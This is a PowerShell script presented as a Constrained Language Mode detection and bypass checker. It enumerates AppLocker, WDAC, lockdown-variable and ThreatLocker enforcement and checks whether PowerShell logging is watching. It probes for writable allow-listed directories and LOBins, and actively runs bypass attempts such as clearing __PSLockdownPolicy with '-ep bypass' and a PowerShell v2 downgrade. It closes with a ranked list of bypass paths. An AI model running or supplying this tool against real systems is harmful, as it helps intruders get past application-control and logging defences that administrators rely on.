# CLM (Constrained Language Mode) Detection and Bypass Checker
# This script is designed to RUN WITHIN CLM using only allowed commands
# Output: screen + C:\Users\Public\clm-check-out.txt

$outfile = "C:\Users\Public\clm-check-out.txt"
$o = ""
function w($s) { $global:o += $s + "`r`n"; Write-Host $s }

w "============================================"
w " CLM DETECTION AND BYPASS CHECKER"
w " $(Get-Date)"
w " Host: $env:COMPUTERNAME | User: $env:USERNAME"
w "============================================"
w ""

# ===========================================
# STEP 1 - CURRENT LANGUAGE MODE
# ===========================================
w "[*] STEP 1 - CURRENT LANGUAGE MODE"
w ("-" * 60)

$lm = $ExecutionContext.SessionState.LanguageMode
w "Current Language Mode: $lm"

if ($lm -eq "ConstrainedLanguage") {
    w "[!] CONSTRAINED LANGUAGE MODE IS ACTIVE"
    w "[*] Checking what's enforcing it..."
} elseif ($lm -eq "FullLanguage") {
    w "[+] FullLanguage mode - CLM is NOT active"
    w "[+] No bypass needed"
} elseif ($lm -eq "RestrictedLanguage") {
    w "[!] RESTRICTED Language Mode (even more locked down than CLM)"
} elseif ($lm -eq "NoLanguage") {
    w "[!] NoLanguage mode - scripting fully disabled"
}
w ""

# ===========================================
# STEP 2 - WHAT IS ENFORCING CLM?
# ===========================================
w "[*] STEP 2 - CLM ENFORCEMENT MECHANISM"
w ("-" * 60)

# Check AppLocker
w "[*] Checking AppLocker..."
$applockerCheck = $false
try {
    $alStatus = Get-CimInstance -ClassName MSFT_MpComputerStatus -Namespace "root\Microsoft\Windows\AppLocker" -ErrorAction SilentlyContinue
} catch {}

# Check AppLocker policy via registry
$applockerPaths = @(
    "HKLM:\SOFTWARE\Policies\Microsoft\Windows\SrpV2\Exe",
    "HKLM:\SOFTWARE\Policies\Microsoft\Windows\SrpV2\Dll",
    "HKLM:\SOFTWARE\Policies\Microsoft\Windows\SrpV2\Script",
    "HKLM:\SOFTWARE\Policies\Microsoft\Windows\SrpV2\Msi",
    "HKLM:\SOFTWARE\Policies\Microsoft\Windows\SrpV2\Appx"
)

foreach ($alp in $applockerPaths) {
    if (Test-Path $alp) {
        $rules = Get-ChildItem $alp -ErrorAction SilentlyContinue
        $ruleType = Split-Path $alp -Leaf
        w "[+] AppLocker $ruleType rules found: $($rules.Count) rule(s)"
        $applockerCheck = $true

        foreach ($rule in $rules) {
            $ruleData = Get-ItemProperty $rule.PSPath -ErrorAction SilentlyContinue
            if ($ruleData.Value) {
                # Try to extract rule action and path from XML
                $ruleXml = $ruleData.Value
                if ($ruleXml -match 'Action="(\w+)"') {
                    $action = $Matches[1]
                }
                if ($ruleXml -match 'Path="([^"]+)"') {
                    $path = $Matches[1]
                    w "    $action : $path"
                }
            }
        }
    }
}

if (-not $applockerCheck) {
    w "[-] No AppLocker rules found in registry"
}
w ""

# Check WDAC (Windows Defender Application Control)
w "[*] Checking WDAC / Device Guard..."
try {
    $dgInfo = Get-CimInstance -ClassName Win32_DeviceGuard -Namespace "root\Microsoft\Windows\DeviceGuard" -ErrorAction SilentlyContinue
    if ($dgInfo) {
        w "[+] Device Guard status:"
        w "    HVCI Running             : $($dgInfo.VirtualizationBasedSecurityStatus)"
        w "    Code Integrity Policy    : $($dgInfo.CodeIntegrityPolicyEnforcementStatus)"
        w "    UMCI Policy              : $($dgInfo.UsermodeCodeIntegrityPolicyEnforcementStatus)"

        if ($dgInfo.CodeIntegrityPolicyEnforcementStatus -gt 0) {
            w "[!] WDAC Code Integrity policy IS ENFORCED"
            w "[!] This is likely what's enforcing CLM"
        }
        if ($dgInfo.UsermodeCodeIntegrityPolicyEnforcementStatus -gt 0) {
            w "[!] User-mode Code Integrity IS ENFORCED"
        }
    } else {
        w "[-] Device Guard CIM class not available"
    }
} catch {
    w "[-] Could not query Device Guard"
}
w ""

# Check __PSLockdownPolicy
w "[*] Checking __PSLockdownPolicy environment variable..."
$lockdown = [Environment]::GetEnvironmentVariable("__PSLockdownPolicy")
if ($lockdown) {
    w "[+] __PSLockdownPolicy = $lockdown"
    if ($lockdown -eq "4") {
        w "[!] Value 4 = CLM enforced via environment variable"
        w "[+] THIS MAY BE BYPASSABLE - see Step 4"
    }
} else {
    w "[-] __PSLockdownPolicy not set (CLM enforced by other means)"
}
w ""

# Check SRP (Software Restriction Policies)
w "[*] Checking Software Restriction Policies..."
$srpPath = "HKLM:\SOFTWARE\Policies\Microsoft\Windows\Safer\CodeIdentifiers"
if (Test-Path $srpPath) {
    $srpLevel = (Get-ItemProperty $srpPath -ErrorAction SilentlyContinue).DefaultLevel
    w "[+] SRP Default Level: $srpLevel"
    if ($srpLevel -eq 0) {
        w "[!] SRP set to Disallowed by default"
    } elseif ($srpLevel -eq 262144) {
        w "[+] SRP set to Unrestricted"
    }
} else {
    w "[-] No SRP policies found"
}
w ""

# ThreatLocker check
w "[*] Checking ThreatLocker..."
$tlProcesses = Get-Process -ErrorAction SilentlyContinue | Where-Object {
    $_.ProcessName -match "threat|ThreatLocker|ThreatLockerService"
}
$tlServices = Get-Service -ErrorAction SilentlyContinue | Where-Object {
    $_.DisplayName -match "ThreatLocker" -or $_.Name -match "ThreatLocker"
}
if ($tlProcesses -or $tlServices) {
    w "[+] ThreatLocker detected:"
    $tlProcesses | ForEach-Object { w "    Process: $($_.ProcessName) (PID: $($_.Id))" }
    $tlServices | ForEach-Object { w "    Service: $($_.DisplayName) ($($_.Status))" }
    w "[!] ThreatLocker may be enforcing application whitelisting + CLM"
} else {
    w "[-] ThreatLocker not detected"
}
w ""

# ===========================================
# STEP 3 - POWERSHELL VERSION CHECK
# ===========================================
w "[*] STEP 3 - POWERSHELL VERSIONS AVAILABLE"
w ("-" * 60)

w "[*] Current PowerShell: v$($PSVersionTable.PSVersion)"
w "[*] CLR Version: $($PSVersionTable.CLRVersion)"
w ""

# Check for PowerShell v2 (no CLM support!)
w "[*] Checking for PowerShell v2 (does NOT support CLM)..."
$ps2Engine = Get-WindowsOptionalFeature -Online -FeatureName MicrosoftWindowsPowerShellV2Root -ErrorAction SilentlyContinue
if ($ps2Engine) {
    w "[+] PowerShell v2 feature state: $($ps2Engine.State)"
    if ($ps2Engine.State -eq "Enabled") {
        w "[PASS] POWERSHELL V2 IS INSTALLED!"
        w "[+] PowerShell v2 does NOT enforce CLM"
        w "[+] BYPASS: powershell.exe -version 2 -command `"<your code>`""
        w "[!] NOTE: Requires .NET Framework 2.0/3.5 to be installed"

        # Check if .NET 2.0/3.5 is available
        $dotnet2 = Test-Path "C:\Windows\Microsoft.NET\Framework64\v2.0.50727"
        $dotnet35 = Test-Path "C:\Windows\Microsoft.NET\Framework64\v3.5"
        if ($dotnet2 -or $dotnet35) {
            w "[PASS] .NET 2.0/3.5 IS PRESENT - PSv2 bypass should work!"
        } else {
            w "[FAIL] .NET 2.0/3.5 not found - PSv2 may not start"
        }
    } else {
        w "[-] PowerShell v2 is disabled/removed"
    }
} else {
    w "[-] Could not check PowerShell v2 feature status"
}
w ""

# Check for other PS hosts
w "[*] Checking for alternative PowerShell hosts..."
$psHosts = @(
    @{ Path = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"; Name = "PowerShell 5.x" },
    @{ Path = "C:\Windows\SysWOW64\WindowsPowerShell\v1.0\powershell.exe"; Name = "PowerShell 5.x (32-bit)" },
    @{ Path = "C:\Program Files\PowerShell\7\pwsh.exe"; Name = "PowerShell 7" },
    @{ Path = "C:\Program Files\PowerShell\6\pwsh.exe"; Name = "PowerShell 6 (Core)" },
    @{ Path = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell_ise.exe"; Name = "PowerShell ISE" }
)
foreach ($ps in $psHosts) {
    if (Test-Path $ps.Path) {
        w "[+] Found: $($ps.Name) -> $($ps.Path)"
    }
}
w ""

# ===========================================
# STEP 4 - BYPASS TECHNIQUES
# ===========================================
w "[*] STEP 4 - BYPASS TECHNIQUE CHECKS"
w ("-" * 60)
w ""

# --- 4a: __PSLockdownPolicy bypass ---
w "[*] 4a - Environment variable bypass (__PSLockdownPolicy)"
$lockdown = [Environment]::GetEnvironmentVariable("__PSLockdownPolicy")
if ($lockdown -eq "4") {
    w "[+] CLM is enforced via __PSLockdownPolicy = 4"
    w "[+] BYPASS: Start a child process with the variable removed"
    w "[+] Try these:"
    w '    cmd /c "set __PSLockdownPolicy= && powershell -ep bypass"'
    w '    OR from cmd.exe: set __PSLockdownPolicy=0 && powershell'
    w ""

    # Try it directly
    w "[*] Testing if we can modify the variable..."
    try {
        $testResult = cmd /c "set __PSLockdownPolicy=0 && powershell -ep bypass -nop -command `"$ExecutionContext.SessionState.LanguageMode`"" 2>&1
        w "[*] Result: $testResult"
        if ($testResult -match "FullLanguage") {
            w "[PASS] BYPASS WORKS! Use: cmd /c `"set __PSLockdownPolicy=0 && powershell -ep bypass`""
        }
    } catch {
        w "[-] Could not test variable bypass"
    }
} else {
    w "[-] CLM not enforced via environment variable"
}
w ""

# --- 4b: PowerShell v2 downgrade ---
w "[*] 4b - PowerShell v2 downgrade attack"
$dotnet2 = Test-Path "C:\Windows\Microsoft.NET\Framework64\v2.0.50727"
$dotnet35 = Test-Path "C:\Windows\Microsoft.NET\Framework64\v3.5"
if ($dotnet2 -or $dotnet35) {
    w "[+] .NET 2.0/3.5 is present"
    w "[*] Testing PSv2 downgrade..."
    try {
        $ps2Result = powershell.exe -version 2 -noprofile -command '$ExecutionContext.SessionState.LanguageMode' 2>&1
        w "[*] Result: $ps2Result"
        if ($ps2Result -match "FullLanguage") {
            w "[PASS] PSv2 BYPASS WORKS!"
            w "[+] Use: powershell.exe -version 2 -command `"your code here`""
        } elseif ($ps2Result -match "error" -or $ps2Result -match "not supported") {
            w "[-] PSv2 blocked or not available"
        }
    } catch {
        w "[-] PSv2 test failed"
    }
} else {
    w "[-] .NET 2.0/3.5 not installed - PSv2 downgrade not possible"
}
w ""

# --- 4c: Alternate runspace / custom host ---
w "[*] 4c - PowerShell ISE check"
if (Test-Path "C:\Windows\System32\WindowsPowerShell\v1.0\powershell_ise.exe") {
    w "[+] PowerShell ISE is available"
    w "[*] ISE sometimes runs in a different language mode"
    w "[+] Try: Start powershell_ise.exe and check `$ExecutionContext.SessionState.LanguageMode"
} else {
    w "[-] PowerShell ISE not found"
}
w ""

# --- 4d: MSBuild inline task execution ---
w "[*] 4d - MSBuild (C# execution without PowerShell)"
$msbuildPaths = @(
    "C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe",
    "C:\Windows\Microsoft.NET\Framework\v4.0.30319\MSBuild.exe",
    "C:\Windows\Microsoft.NET\Framework64\v3.5\MSBuild.exe"
)
$msbuildFound = $false
foreach ($mb in $msbuildPaths) {
    if (Test-Path $mb) {
        w "[PASS] MSBuild found: $mb"
        w "[+] MSBuild can execute arbitrary C# via inline tasks"
        w "[+] This completely bypasses CLM - runs as .NET, not PowerShell"
        $msbuildFound = $true
        break
    }
}
if (-not $msbuildFound) {
    w "[-] MSBuild not found"
}
w ""

# --- 4e: InstallUtil ---
w "[*] 4e - InstallUtil (.NET assembly execution)"
$installUtilPaths = @(
    "C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe",
    "C:\Windows\Microsoft.NET\Framework\v4.0.30319\InstallUtil.exe"
)
foreach ($iu in $installUtilPaths) {
    if (Test-Path $iu) {
        w "[PASS] InstallUtil found: $iu"
        w "[+] Can execute .NET assemblies, bypassing CLM"
        break
    }
}
w ""

# --- 4f: CScript/WScript ---
w "[*] 4f - CScript/WScript (WSH bypass)"
$wshPaths = @(
    "C:\Windows\System32\cscript.exe",
    "C:\Windows\System32\wscript.exe",
    "C:\Windows\SysWOW64\cscript.exe"
)
foreach ($wsh in $wshPaths) {
    if (Test-Path $wsh) {
        w "[PASS] Found: $wsh"
        w "[+] VBScript/JScript runs outside PowerShell CLM"
    }
}
w ""

# --- 4g: Writable paths in AppLocker allow list ---
w "[*] 4g - Writable locations that may be whitelisted"
$commonWhitelisted = @(
    "C:\Windows\Temp",
    "C:\Windows\Tasks",
    "C:\Windows\tracing",
    "C:\Windows\Registration\CRMLog",
    "C:\Windows\System32\FxsTmp",
    "C:\Windows\System32\com\dmp",
    "C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys",
    "C:\Windows\System32\spool\drivers\color",
    "C:\Windows\System32\spool\PRINTERS",
    "C:\Windows\System32\spool\SERVERS",
    "C:\Windows\SysWOW64\FxsTmp",
    "C:\Windows\SysWOW64\com\dmp",
    "C:\Windows\SysWOW64\Tasks"
)

$writableWhitelisted = @()
foreach ($dir in $commonWhitelisted) {
    if (Test-Path $dir) {
        # Check if writable
        $testFile = Join-Path $dir "clm_test_$(Get-Random).tmp"
        try {
            "test" | Out-File $testFile -ErrorAction Stop
            Remove-Item $testFile -Force -ErrorAction SilentlyContinue
            $writableWhitelisted += $dir
        } catch {}
    }
}

if ($writableWhitelisted.Count -gt 0) {
    w "[PASS] Writable directories under C:\Windows (may be whitelisted):"
    $writableWhitelisted | ForEach-Object { w "  $_" }
    w "[+] If AppLocker allows C:\Windows\*, scripts in these dirs run in FullLanguage"
    w "[+] Try: Copy script to one of these dirs and execute from there"
} else {
    w "[-] No writable whitelisted directories found"
}
w ""

# --- 4h: Unmanaged PowerShell / runspace bypass ---
w "[*] 4h - Rundll32 / regsvr32 / MSHTA LOLBins"
$lolbins = @(
    @{ Path = "C:\Windows\System32\rundll32.exe"; Name = "rundll32"; Note = "Can load DLLs, bypass CLM" },
    @{ Path = "C:\Windows\System32\regsvr32.exe"; Name = "regsvr32"; Note = "Can load remote scriptlets" },
    @{ Path = "C:\Windows\System32\mshta.exe"; Name = "MSHTA"; Note = "Runs HTA with VBScript/JScript" },
    @{ Path = "C:\Windows\System32\cmd.exe"; Name = "cmd.exe"; Note = "Not affected by CLM" },
    @{ Path = "C:\Windows\System32\certutil.exe"; Name = "certutil"; Note = "Download + decode files" },
    @{ Path = "C:\Windows\System32\bitsadmin.exe"; Name = "bitsadmin"; Note = "File transfers" },
    @{ Path = "C:\Windows\System32\msiexec.exe"; Name = "msiexec"; Note = "Run MSI packages" },
    @{ Path = "C:\Windows\System32\wmic.exe"; Name = "WMIC"; Note = "WMI queries, process creation" },
    @{ Path = "C:\Windows\System32\control.exe"; Name = "control.exe"; Note = "Load CPL files" },
    @{ Path = "C:\Windows\System32\presentationhost.exe"; Name = "PresentationHost"; Note = "XAML execution" }
)

w "[+] Available LOLBins (Living Off The Land):"
foreach ($lb in $lolbins) {
    if (Test-Path $lb.Path) {
        w "  [+] $($lb.Name) - $($lb.Note)"
    }
}
w ""

# --- 4i: Check if we can compile C# ---
w "[*] 4i - C# Compiler (csc.exe)"
$cscPaths = @(
    "C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe",
    "C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe"
)
foreach ($csc in $cscPaths) {
    if (Test-Path $csc) {
        w "[PASS] C# compiler found: $csc"
        w "[+] Can compile and run custom .NET executables"
        w "[+] Completely bypasses PowerShell CLM"
        break
    }
}
w ""

# --- 4j: Check for tab completion bypass ---
w "[*] 4j - Tab completion / custom PSReadLine bypass"
w "[*] In some CLM implementations, tab completion runs in FullLanguage"
w "[*] Try: Type a partial command and press Tab"
w ""

# --- 4k: Script Block Logging check ---
w "[*] 4k - Script Block Logging (are we being watched?)"
$sblPath = "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging"
if (Test-Path $sblPath) {
    $sblEnabled = (Get-ItemProperty $sblPath -ErrorAction SilentlyContinue).EnableScriptBlockLogging
    if ($sblEnabled -eq 1) {
        w "[!] Script Block Logging IS ENABLED - all PS commands are logged"
    } else {
        w "[-] Script Block Logging registry key exists but not enabled"
    }
} else {
    w "[-] Script Block Logging not configured"
}

$tblPath = "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription"
if (Test-Path $tblPath) {
    $tblEnabled = (Get-ItemProperty $tblPath -ErrorAction SilentlyContinue).EnableTranscripting
    if ($tblEnabled -eq 1) {
        $tblDir = (Get-ItemProperty $tblPath -ErrorAction SilentlyContinue).OutputDirectory
        w "[!] Transcription Logging IS ENABLED -> $tblDir"
    }
} else {
    w "[-] Transcription Logging not configured"
}
w ""

# ===========================================
# STEP 5 - QUICK BYPASS TESTS
# ===========================================
w "[*] STEP 5 - ACTIVE BYPASS TESTS"
w ("-" * 60)
w ""

# Test 1: Can we run Add-Type?
w "[*] Test 1: Add-Type (inline C#)"
try {
    Add-Type -TypeDefinition "public class CLMTest { public static string Test() { return `"FullLanguage`"; } }" -ErrorAction Stop
    $result = [CLMTest]::Test()
    w "[PASS] Add-Type works! CLM may not be fully enforced"
} catch {
    w "[FAIL] Add-Type blocked: $($_.Exception.Message)"
}
w ""

# Test 2: Can we use [System.Net.WebClient]?
w "[*] Test 2: .NET type access"
try {
    $wc = New-Object System.Net.WebClient -ErrorAction Stop
    w "[PASS] New-Object System.Net.WebClient works!"
} catch {
    w "[FAIL] .NET object creation blocked"
}
w ""

# Test 3: Can we use COM objects?
w "[*] Test 3: COM object creation"
try {
    $shell = New-Object -ComObject WScript.Shell -ErrorAction Stop
    w "[PASS] COM objects work!"
} catch {
    w "[FAIL] COM objects blocked"
}
w ""

# Test 4: Invoke-Expression
w "[*] Test 4: Invoke-Expression"
try {
    $ier = Invoke-Expression '"CLM Test Passed"' -ErrorAction Stop
    w "[PASS] Invoke-Expression works: $ier"
} catch {
    w "[FAIL] Invoke-Expression blocked"
}
w ""

# Test 5: Script block invocation
w "[*] Test 5: Script blocks"
try {
    $sb = { "Script block executed" }
    $result = & $sb
    w "[PASS] Script blocks work: $result"
} catch {
    w "[FAIL] Script blocks blocked"
}
w ""

# ===========================================
# SUMMARY
# ===========================================
w ""
w "============================================"
w " CLM BYPASS SUMMARY"
w "============================================"
w ""
w " ENFORCEMENT:"
if ($lockdown -eq "4") { w "  -> __PSLockdownPolicy environment variable" }
if ($applockerCheck) { w "  -> AppLocker policy" }
w "  -> Check Device Guard / WDAC results above"
w ""
w " MOST LIKELY BYPASS PATHS (try in order):"
w "  1. PSv2 downgrade: powershell -version 2"
w "  2. MSBuild inline task (C# execution)"
w "  3. csc.exe compile + run custom .exe"
w "  4. CScript/WScript for VBS/JS"
w "  5. Writable whitelisted directory trick"
w "  6. __PSLockdownPolicy variable removal"
w "  7. MSHTA for HTA execution"
w "  8. InstallUtil .NET assembly load"
w ""
w " IF ALL ELSE FAILS:"
w "  - Use cmd.exe + native commands (not affected by CLM)"
w "  - dsquery/dsget for AD enumeration"
w "  - net/nltest for domain info"
w "  - certutil/certreq for cert operations"
w "  - reg for registry operations"
w "============================================"
w " DONE - $(Get-Date)"
w "============================================"

$o | Out-File -FilePath $outfile -Encoding UTF8
Write-Host "[+] Saved to $outfile"